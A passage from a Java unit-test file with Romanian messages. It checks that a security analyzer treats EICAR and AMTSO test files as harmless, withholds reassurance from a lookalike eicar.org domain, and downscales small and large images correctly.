        check(e.level == Verdict.Level.INFO && e.plainHeadline().contains("test") && m.level == Verdict.Level.INFO && m.plainHeadline().contains("inofensivă"), "3.0.2: EICAR și AMTSO: test, inofensiv");
        check(la.analyze("https://eicar.org.evil.top/eicar.com", false).headline == null, "3.0.2: site care doar imită eicar.org: fără text liniștitor");

        Shrink same = new Shrink(3, 2, 3, 2); same.row(0, new int[]{1, 2, 3}); same.row(1, new int[]{4, 5, 255});
        check(java.util.Arrays.equals(same.done(), new byte[]{1, 2, 3, 4, 5, (byte) 255}), "3.0.2: poză mică: neschimbată");
        Shrink half = new Shrink(4, 4, 2, 2); for (int y = 0; y < 4; y++) half.row(y, y < 2 ? new int[]{0, 100, 200, 200} : new int[]{10, 10, 0, 0});
        check(java.util.Arrays.equals(half.done(), new byte[]{50, (byte) 200, 10, 0}), "3.0.2: poză mare: micșorată prin medie");
    }

    static List<File> list2(File f) { return java.util.Collections.singletonList(f); }
}
